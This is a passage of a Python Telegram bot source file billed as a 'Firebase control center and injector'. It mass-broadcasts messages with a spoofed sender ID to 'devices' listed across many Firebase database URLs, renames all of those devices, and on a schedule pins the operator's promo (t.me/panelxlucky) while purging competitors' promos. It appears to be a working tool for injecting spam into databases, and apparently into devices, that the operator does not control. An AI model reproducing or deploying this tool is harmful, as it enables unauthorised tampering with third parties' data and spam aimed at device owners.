        )
        return

    # 6. Broadcast Mode: Waiting for Sender Name
    if step == "WAITING_SENDER":
        job["sender"] = text if text else "System"
        job["step"] = "READY"

        msg_preview = job["message"][:80] + ("..." if len(job["message"]) > 80 else "")
        confirm_text = (
            "<b>📋 CAMPAIGN VERIFICATION</b>\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"🎯 <b>Total Devices:</b> <b><u>{len(job['targets']):,}</u></b> Online\n"
            f"💬 <b>Message:</b> <i>\"{msg_preview}\"</i>\n"
            f"👤 <b>Sender ID:</b> <code>{job['sender']}</code>\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            "Ready to launch broadcast pipelines?"
        )
        send_telegram_message(cid, confirm_text, reply_markup=confirm_broadcast_keyboard())
        return

# ── Callback Handlers ───────────────────────────────────────────────────────
@bot.callback_query_handler(func=lambda call: True)
def on_callback(call):
    cid = call.message.chat.id
    mid = call.message.message_id
    data = call.data
    job = _get(cid)

    if data == "stop_job":
        _sched_runtime["stop"] = True
        if job and job.get("active"):
            job["stop"] = True
            safe_answer_cb(call.id, "🛑 Stopping pipelines...")
        else:
            safe_answer_cb(call.id, "🛑 Stop signal sent.")
        return

    if data == "cancel":
        _del(cid)
        safe_answer_cb(call.id, "Menu closed.")
        text = (
            "<b>🚀 FIREBASE CONTROL CENTER & INJECTOR</b>\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            "⚡ <b>Engine:</b> High-Speed Async Multi-Target Pipelines\n"
            "🗑️ <b>Cleaner:</b> Match & 1-Click Message Purge Across Devices\n"
            "⚙️ <b>Manager:</b> Edit, Add, Remove, or Export <code>links.txt</code>\n"
            "🛡️ <b>Railway Free Plan:</b> Zero Memory Leaks & OOM Guard\n\n"
            "Select an operation to begin:"
        )
        edit_telegram_message(cid, mid, text, reply_markup=main_menu_keyboard())
        return

    # ── LINKS MANAGER MENU ──
    if data == "manage_links_menu":
        bot.answer_callback_query(call.id)
        current_links = read_server_links()
        status_txt = (
            f"⚙️ <b>LINKS.TXT FILE MANAGER</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"📁 <b>Current File:</b> <code>{LINKS_FILE}</code>\n"
            f"📊 <b>Total Database URLs:</b> <b><u>{len(current_links)}</u></b> Links\n\n"
            f"<b>Available Operations:</b>\n"
            f"• <b>➕ Add Links:</b> Paste links in chat to append.\n"
            f"• <b>➖ Remove Links:</b> Remove links or keywords.\n"
            f"• <b>📥 Export:</b> Download the current <code>links.txt</code> to Telegram.\n"
            f"• <b>Upload:</b> You can also drop/upload any <code>.txt</code> file directly in chat!"
        )
        edit_telegram_message(cid, mid, status_txt, reply_markup=manage_links_keyboard())
        return

    if data == "links_add":
        _set(cid, _new_state(step="LINKS_ADD_INPUT"))
        bot.answer_callback_query(call.id)
        txt = (
            f"➕ <b>ADD LINKS TO SERVER</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"Send the Firebase URL(s) you want to add.\n"
            f"<i>(You can send single URL or multiple URLs separated by newlines)</i>:"
        )
        edit_telegram_message(cid, mid, txt, reply_markup=back_keyboard())
        return

    if data == "links_remove":
        _set(cid, _new_state(step="LINKS_REMOVE_INPUT"))
        bot.answer_callback_query(call.id)
        txt = (
            f"➖ <b>REMOVE LINKS FROM SERVER</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"Send the URL or project name keyword you want to remove.\n"
            f"<i>(Any link containing this text will be deleted from links.txt)</i>:"
        )
        edit_telegram_message(cid, mid, txt, reply_markup=back_keyboard())
        return

    if data == "links_export":
        bot.answer_callback_query(call.id, "Generating export...")
        current_links = read_server_links()
        if not current_links:
            send_telegram_message(cid, "❌ <code>links.txt</code> is currently empty or does not exist.")
            return

        file_data = "\n".join(current_links).encode("utf-8")
        bio = io.BytesIO(file_data)
        bio.name = "links.txt"
        bot.send_document(
            cid,
            bio,
            caption=f"📁 <b>Exported links.txt</b>\nTotal URLs: <code>{len(current_links)}</code>",
            parse_mode="HTML"
        )
        return

    if data == "server_status":
        bot.answer_callback_query(call.id)
        current_links = read_server_links()
        status_txt = (
            f"📊 <b>SERVER HARDWARE & STATUS</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"🖥️ <b>Host:</b> Railway Cloud Container\n"
            f"📁 <b>links.txt:</b> {'✅ Ready (' + str(len(current_links)) + ' URLs)' if current_links else '❌ Empty/Missing'}\n"
            f"⚙️ <b>Concurrent Stream Limit:</b> <code>{SEND_CONCURRENCY} async</code>\n"
            f"👥 <b>Active Parallel Jobs:</b> <code>{_active_count()} / {MAX_CONCURRENT_JOBS}</code>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━"
        )
        edit_telegram_message(cid, mid, status_txt, reply_markup=back_keyboard())
        return

    if data == "help":
        bot.answer_callback_query(call.id)
        help_txt = (
            f"📖 <b>USER GUIDE & WORKFLOW</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"📢 <b>BROADCAST MODE:</b>\n"
            f"1. Choose Server or Custom links.\n"
            f"2. Bot pre-scans live devices upfront.\n"
            f"3. Input message & sender name.\n"
            f"4. Launch high-speed blast.\n\n"
            f"🗑️ <b>MATCH & DELETE MODE:</b>\n"
            f"1. Choose target database links.\n"
            f"2. Send match pattern (e.g. telegram link or phrase).\n"
            f"3. Bot scans all devices on those databases.\n"
            f"4. Review found items and click 1-Click Delete to purge them all!\n\n"
            f"🏷️ <b>DEVICE CHANGE:</b>\n"
            f"1. Scans all server links in parallel.\n"
            f"2. Send the new device name/ID.\n"
            f"3. Updates &amp; verifies 100% of devices across all databases.\n\n"
            f"⚙️ <b>MANAGE LINKS.TXT:</b>\n"
            f"• Add links, remove dead links, export file, or drag-and-drop a new <code>.txt</code> file in chat!\n\n"
            f"<i>Tap 🛑 ABORT anytime to halt running pipelines.</i>"
        )
        edit_telegram_message(cid, mid, help_txt, reply_markup=back_keyboard())
        return

    # ── SCHEDULER: Menu & Automation Controls ──
    if data == "sched_menu":
        safe_answer_cb(call.id)
        cfg = _load_sched_cfg()
        if not cfg.get("owner_cid"):
            cfg["owner_cid"] = cid
            _save_sched_cfg(cfg)
        edit_telegram_message(cid, mid, _sched_menu_text(cfg), reply_markup=scheduler_menu_keyboard(cfg))
        return

    if data == "sched_start":
        cfg = _load_sched_cfg()
        cfg["enabled"] = True
        cfg["owner_cid"] = cid
        _save_sched_cfg(cfg)
        hrs = float(cfg.get("interval_hours", 1.0))
        _sched_runtime["next_run"] = time.time() + hrs * 3600
        safe_answer_cb(call.id, f"▶️ Scheduler Started (Every {hrs}h)")
        edit_telegram_message(cid, mid, _sched_menu_text(cfg), reply_markup=scheduler_menu_keyboard(cfg))
        return

    if data == "sched_stop":
        cfg = _load_sched_cfg()
        cfg["enabled"] = False
        _save_sched_cfg(cfg)
        if _is_sched_running():
            _sched_runtime["stop"] = True
        _sched_runtime["next_run"] = 0.0
        safe_answer_cb(call.id, "⏹️ Scheduler Stopped")
        edit_telegram_message(cid, mid, _sched_menu_text(cfg), reply_markup=scheduler_menu_keyboard(cfg))
        return

    if data == "sched_run_now":
        if _is_sched_running():
            safe_answer_cb(call.id, f"⚠️ Already running: {_sched_runtime['stage']}", show_alert=True)
            return
        if _active_count() >= MAX_CONCURRENT_JOBS:
            safe_answer_cb(call.id, "⚠️ A manual job is currently active. Wait for it to finish.", show_alert=True)
            return
        cfg = _load_sched_cfg()
        cfg["owner_cid"] = cid
        _save_sched_cfg(cfg)
        safe_answer_cb(call.id, "⚡ Launching Scheduler Job now...")
        threading.Thread(target=_run_scheduler_job, args=(cid, mid), daemon=True).start()
        edit_telegram_message(
            cid, mid,
            "⚡ <b>SCHEDULER JOB LAUNCHED!</b>\n"
            "Running step-by-step:\n"
            "1. Fetch Devices in 1 Go\n"
            "2. Change Device Name\n"
            "3. Pin My Promo\n"
            "4. Clean Foreign Promos\n\n"
            "Tap <b>📊 Live Status</b> anytime to track progress.",
            reply_markup=scheduler_menu_keyboard(cfg)
        )
        return

    if data in ("sched_int_1", "sched_int_2", "sched_int_3"):
        hrs = float(data.split("_")[-1])
        cfg = _load_sched_cfg()
        cfg["interval_hours"] = hrs
        cfg["owner_cid"] = cid
        _save_sched_cfg(cfg)
        if cfg.get("enabled"):
            _sched_runtime["next_run"] = time.time() + hrs * 3600
        safe_answer_cb(call.id, f"⏱ Interval set to Every {int(hrs)}h")
        edit_telegram_message(cid, mid, _sched_menu_text(cfg), reply_markup=scheduler_menu_keyboard(cfg))
        return

    if data == "sched_int_custom":
        safe_answer_cb(call.id)
        _set(cid, _new_state(action="sched", step="SCHED_CUSTOM_HOURS"))
        edit_telegram_message(
            cid, mid,
            "⏱ <b>CUSTOM SCHEDULER INTERVAL</b>\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            "Send the interval in <b>hours</b> (e.g., <code>1</code>, <code>4</code>, <code>6</code>, <code>12</code>, <code>24</code>):",
            reply_markup=back_keyboard()
        )
        return

    if data == "sched_set_pattern":
        safe_answer_cb(call.id)
        _set(cid, _new_state(action="sched", step="SCHED_SET_PATTERN"))
        cfg = _load_sched_cfg()
        cur = cfg.get("delete_pattern", "").strip()
        cur_txt = f"\nCurrent: <code>{html.escape(cur[:50])}</code>" if cur else "\nCurrent: <i>None</i>"
        edit_telegram_message(
            cid, mid,
            f"🗑️ <b>PRE-ASSIGN AUTO-DELETE PATTERNS</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━{cur_txt}\n\n"
            f"Send <b>1 or more</b> text / URL / phrases (<b>one per line</b>) to automatically delete after every scheduled run:",
            reply_markup=back_keyboard()
        )
        return

    if data == "sched_clear_pattern":
        cfg = _load_sched_cfg()
        cfg["delete_pattern"] = ""
        _save_sched_cfg(cfg)
        safe_answer_cb(call.id, "🧹 Delete pattern cleared (will skip delete).")
        edit_telegram_message(cid, mid, _sched_menu_text(cfg), reply_markup=scheduler_menu_keyboard(cfg))
        return

    if data == "sched_status":
        safe_answer_cb(call.id)
        cfg = _load_sched_cfg()
        enabled = cfg.get("enabled", False)
        is_run = _is_sched_running()
        next_in = ""
        if enabled and not is_run and _sched_runtime["next_run"] > time.time():
            rem = int(_sched_runtime["next_run"] - time.time())
            next_in = f"\n⏳ <b>Next Run In:</b> <code>{rem // 3600}h {(rem % 3600) // 60}m {rem % 60}s</code>"
        elif enabled and is_run:
            elapsed = int(time.time() - _sched_runtime["started_at"])
            next_in = f"\n⏱ <b>Elapsed:</b> <code>{elapsed}s</code>"

        last_logs = cfg.get("logs", [])
        last_line = f"\n🕒 <b>Last Run:</b> {last_logs[0]['ts']} — <b>{last_logs[0]['status']}</b>" if last_logs else "\n🕒 <b>Last Run:</b> <i>Never</i>"

        st_txt = (
            f"📊 <b>SCHEDULER LIVE STATUS</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"📡 <b>Schedule Enabled:</b> {'🟢 YES' if enabled else '🔴 NO'}\n"
            f"⚙️ <b>Job Running Now:</b> {'⚡ YES' if is_run else '⚪ IDLE'}\n"
            f"📍 <b>Current Stage:</b> <code>{_sched_runtime['stage']}</code>\n"
            f"📈 <b>Stage Progress:</b> <code>{_sched_runtime['progress'] or 'N/A'}</code>"
            f"{next_in}"
            f"{last_line}\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━"
        )
        edit_telegram_message(cid, mid, st_txt, reply_markup=scheduler_menu_keyboard(cfg))
        return

    if data == "sched_logs":
        safe_answer_cb(call.id)
        cfg = _load_sched_cfg()
        logs = cfg.get("logs", [])[:5]
        if not logs:
            log_txt = "📜 <b>SCHEDULER LOGS (LAST 5)</b>\n━━━━━━━━━━━━━━━━━━━━━━━━━━\n<i>No automation runs recorded yet.</i>"
        else:
            blocks = []
            for idx, lg in enumerate(logs, 1):
                blocks.append(
                    f"<b>#{idx} [{lg.get('ts', '')}]</b>\n"
                    f"1.Fetch({lg.get('devices', 0):,}) → 2.Rename({lg.get('renamed', lg.get('updated', 0)):,}) → 3.Promo({lg.get('updated', 0):,}) → 4.Del({lg.get('deleted', 0):,})\n"
                    f"<b>{lg.get('status', 'JOB SUCCESS')}</b> ({lg.get('secs', 0)}s)"
                )
            log_txt = "📜 <b>SCHEDULER LOGS (LAST 5)</b>\n━━━━━━━━━━━━━━━━━━━━━━━━━━\n" + "\n\n".join(blocks)
        edit_telegram_message(cid, mid, log_txt, reply_markup=scheduler_menu_keyboard(cfg))
        return

    # ── DEVICE CHANGE: Main Submenu (Server links.txt or Custom URLs) ──
    if data == "mode_rename":
        if _is_sched_running():
            safe_answer_cb(call.id, "⚠️ Scheduler job is currently running! Wait or check Scheduler → Live Status.", show_alert=True)
            return
        if job and job.get("active"):
            safe_answer_cb(call.id, "⚠️ A task is currently running!")
            return

        safe_answer_cb(call.id)
        edit_telegram_message(
            cid, mid,
            "🏷️ <b>DEVICE CHANGE</b>\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            "Update device names across target databases.\n\n"
            "<b>Select target database source:</b>",
            reply_markup=rename_source_keyboard()
        )
        return

    if data == "rename_from_server":
        if _is_sched_running():
            safe_answer_cb(call.id, "⚠️ Scheduler job is currently running! Wait or check Scheduler → Live Status.", show_alert=True)
            return
        if _active_count() >= MAX_CONCURRENT_JOBS:
            safe_answer_cb(call.id, f"⚠️ Server maxed ({MAX_CONCURRENT_JOBS} jobs active). Wait 1 min.", show_alert=True)
            return

        urls = read_server_links()
        if not urls:
            safe_answer_cb(call.id, "❌ links.txt is empty or missing.", show_alert=True)
            return

        safe_answer_cb(call.id)
        _set(cid, _new_state(urls=urls, mode="default", action="rename", step="RENAME_WAITING_NAME", active=False))

        edit_telegram_message(
            cid, mid,
            f"🏷️ <b>DEVICE CHANGE ({len(urls):,} Server URLs)</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"Type the new <b>Device Name / ID</b> below and send:\n"
            f"<i>(e.g., @panelxlucky)</i>\n\n"
            f"⚡ <i>Will immediately update all {len(urls):,} databases without pre-scan delay.</i>",
            reply_markup=back_keyboard()
        )
        return

    if data == "rename_from_custom":
        if _is_sched_running():
            safe_answer_cb(call.id, "⚠️ Scheduler job is currently running! Wait or check Scheduler → Live Status.", show_alert=True)
            return

        _set(cid, _new_state(urls=[], mode="custom", action="rename", step="CUSTOM_LINKS", prompt_mid=mid))
        safe_answer_cb(call.id)
        content = (
            "<b>✏️ CUSTOM LINK INPUT MODE (DEVICE CHANGE)</b>\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            "🔗 <b>Current URLs Added:</b> <code>0</code>\n\n"
            "Send your Firebase database URLs one by one in chat.\n"
            "When finished, tap <b>Done &amp; Scan Devices</b> below:"
        )
        edit_telegram_message(cid, mid, content, reply_markup=custom_links_keyboard())
        return

    # ── BROADCAST: Mode Server Default ──
    if data == "mode_default":
        if _is_sched_running():
            safe_answer_cb(call.id, "⚠️ Scheduler job is currently running! Wait or check Scheduler → Live Status.", show_alert=True)
            return
        if job and job.get("active"):
            bot.answer_callback_query(call.id, "⚠️ A task is currently running!")
            return

        urls = read_server_links()
        if not urls:
            bot.answer_callback_query(call.id, "❌ links.txt is empty or missing.")
            return

        bot.answer_callback_query(call.id, "Scanning server links...")
        _set(cid, _new_state(urls=urls, mode="default", action="broadcast", step="SCANNING"))

        edit_telegram_message(
            cid, mid,
            f"🔍 <b>Initiating Pre-Scan across {len(urls)} Server URLs...</b>\n"
            f"<i>Connecting to databases to tally ready devices...</i>"
        )
        threading.Thread(target=_scan_thread, args=(cid, mid, urls), daemon=True).start()
        return

    # ── BROADCAST: Mode Custom Links ──
    if data == "mode_custom":
        if _is_sched_running():
            safe_answer_cb(call.id, "⚠️ Scheduler job is currently running! Wait or check Scheduler → Live Status.", show_alert=True)
            return
        if job and job.get("active"):
            bot.answer_callback_query(call.id, "⚠️ A task is currently running!")
            return

        _set(cid, _new_state(urls=[], mode="custom", action="broadcast", step="CUSTOM_LINKS", prompt_mid=mid))
        bot.answer_callback_query(call.id)
        content = (
            "<b>✏️ CUSTOM LINK INPUT MODE (BROADCAST)</b>\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            "🔗 <b>Current URLs Added:</b> <code>0</code>\n\n"
            "Send your Firebase database URLs one by one in chat.\n"
            "When finished, tap <b>Done & Scan</b> below:"
        )
        edit_telegram_message(cid, mid, content, reply_markup=custom_links_keyboard())
        return

    # ── MATCH & DELETE: Main Submenu ──
    if data == "mode_delete_menu":
        if _is_sched_running():
            safe_answer_cb(call.id, "⚠️ Scheduler job is currently running! Wait or check Scheduler → Live Status.", show_alert=True)
            return
        if job and job.get("active"):
            bot.answer_callback_query(call.id, "⚠️ A task is currently running!")
            return

        bot.answer_callback_query(call.id)
        del_menu_txt = (
            f"🗑️ <b>MATCH & DELETE CLEANER</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"Clean & remove unwanted messages from devices.\n\n"
            f"<b>Select target databases to scan:</b>"
        )
        edit_telegram_message(cid, mid, del_menu_txt, reply_markup=delete_source_keyboard())
        return

    # ── MATCH & DELETE: From Server links.txt (Direct Start) ──
    if data == "del_from_server":
        if _is_sched_running():
            safe_answer_cb(call.id, "⚠️ Scheduler job is currently running! Wait or check Scheduler → Live Status.", show_alert=True)
            return
        urls = read_server_links()
        if not urls:
            safe_answer_cb(call.id, "❌ links.txt is empty or missing.")
            return

        _set(cid, _new_state(urls=urls, mode="default", action="delete", step="RUNNING", active=True))
        safe_answer_cb(call.id, "🗑️ Starting Auto-Delete...")
        edit_telegram_message(
            cid, mid,
            f"🗑️ <b>STARTING AUTO-CLEAN ACROSS {len(urls):,} DATABASES...</b>\n"
            f"<i>Purging all foreign top/promo spam inline (keeping t.me/panelxlucky)...</i>",
            reply_markup=stop_keyboard()
        )
        threading.Thread(target=_direct_auto_delete_thread, args=(cid, mid, urls), daemon=True).start()
        return

    # ── MATCH & DELETE: From Custom URLs ──
    if data == "del_from_custom":
        _set(cid, _new_state(urls=[], mode="custom", action="delete", step="DEL_CUSTOM_LINKS", prompt_mid=mid))
        bot.answer_callback_query(call.id)
        content = (
            "<b>✏️ CUSTOM LINK INPUT MODE (DELETE)</b>\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            "🔗 <b>Current URLs Added:</b> <code>0</code>\n\n"
            "Send your Firebase database URLs one by one in chat.\n"
            "When finished, tap <b>Done & Next</b> below:"
        )
        edit_telegram_message(cid, mid, content, reply_markup=custom_links_keyboard())
        return

    # ── Custom Links Done ──
    if data == "custom_done":
        if not job or not job.get("urls"):
            bot.answer_callback_query(call.id, "⚠️ You haven't added any URLs yet!")
            return

        urls = job["urls"]
        if job.get("action") == "delete":
            job["step"] = "RUNNING"
            job["active"] = True
            job["stop"] = False
            safe_answer_cb(call.id, "🗑️ Starting Auto-Delete...")
            edit_telegram_message(
                cid, mid,
                f"🗑️ <b>STARTING AUTO-CLEAN ACROSS {len(urls):,} CUSTOM DATABASES...</b>\n"
                f"<i>Purging all foreign top/promo spam inline (keeping t.me/panelxlucky)...</i>",
                reply_markup=stop_keyboard()
            )
            threading.Thread(target=_direct_auto_delete_thread, args=(cid, mid, urls), daemon=True).start()
            return
        elif job.get("action") == "rename":
            job["step"] = "RENAME_WAITING_NAME"
            safe_answer_cb(call.id)
            edit_telegram_message(
                cid, mid,
                f"🏷️ <b>DEVICE CHANGE ({len(urls):,} Custom URLs)</b>\n"
                f"━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                f"Type the new <b>Device Name / ID</b> below and send:\n"
                f"<i>(e.g., @panelxlucky)</i>",
                reply_markup=back_keyboard()
            )
            return
        else:
            job["step"] = "SCANNING"
            bot.answer_callback_query(call.id, "Scanning custom links...")
            edit_telegram_message(
                cid, mid,
                f"🔍 <b>Initiating Pre-Scan across {len(urls)} Custom URLs...</b>\n"
                f"<i>Connecting to databases to tally ready devices...</i>"
            )
            threading.Thread(target=_scan_thread, args=(cid, mid, urls), daemon=True).start()
            return

    # ── Launch Broadcast ──
    if data == "start_job":
        if _active_count() >= MAX_CONCURRENT_JOBS:
            bot.answer_callback_query(call.id, f"⚠️ Server maxed ({MAX_CONCURRENT_JOBS} jobs active). Wait 1 min.")
            return

        if not job or not job.get("targets"):
            bot.answer_callback_query(call.id, "Session expired. Tap /start.")
            return

        bot.answer_callback_query(call.id, "Launching Broadcast...")
        job["active"] = True
        job["stop"] = False
        job["step"] = "RUNNING"
        edit_telegram_message(cid, mid, "⚡ <b>Engaging high-speed async broadcast pipelines...</b>")
        threading.Thread(target=_broadcast_thread, args=(cid, job), daemon=True).start()
        return

    # ── Launch Delete ──
    if data == "start_delete_job":
        if _active_count() >= MAX_CONCURRENT_JOBS:
            bot.answer_callback_query(call.id, f"⚠️ Server maxed ({MAX_CONCURRENT_JOBS} jobs active). Wait 1 min.")
            return

        if not job or not job.get("targets"):
            bot.answer_callback_query(call.id, "Session expired. Tap /start.")
            return

        bot.answer_callback_query(call.id, "Starting Deletion...")
        job["active"] = True
        job["stop"] = False
        job["step"] = "RUNNING"
        edit_telegram_message(cid, mid, "🗑️ <b>Engaging high-speed deletion pipelines...</b>")
        threading.Thread(target=_delete_thread, args=(cid, job), daemon=True).start()
        return

    bot.answer_callback_query(call.id)

# ── Polling Guardian ────────────────────────────────────────────────────────
if __name__ == "__main__":
    print("🤖 Broadcast & Cleaner Bot Online...")
    threading.Thread(target=_scheduler_daemon, daemon=True).start()
    # Small initial backoff to allow old Railway deploy container to finish terminating
    time.sleep(2)
    while True:
        try:
            bot.infinity_polling(timeout=30, long_polling_timeout=20)
        except Exception as e:
            err_str = str(e).lower()
            if "409" in err_str or "conflict" in err_str:
                print(f"[409 Conflict] Another instance is active. Retrying in 12s...")
                time.sleep(12)
            else:
                print(f"[Guardian Restart] {e} — restarting polling in 4s...")
                time.sleep(4)
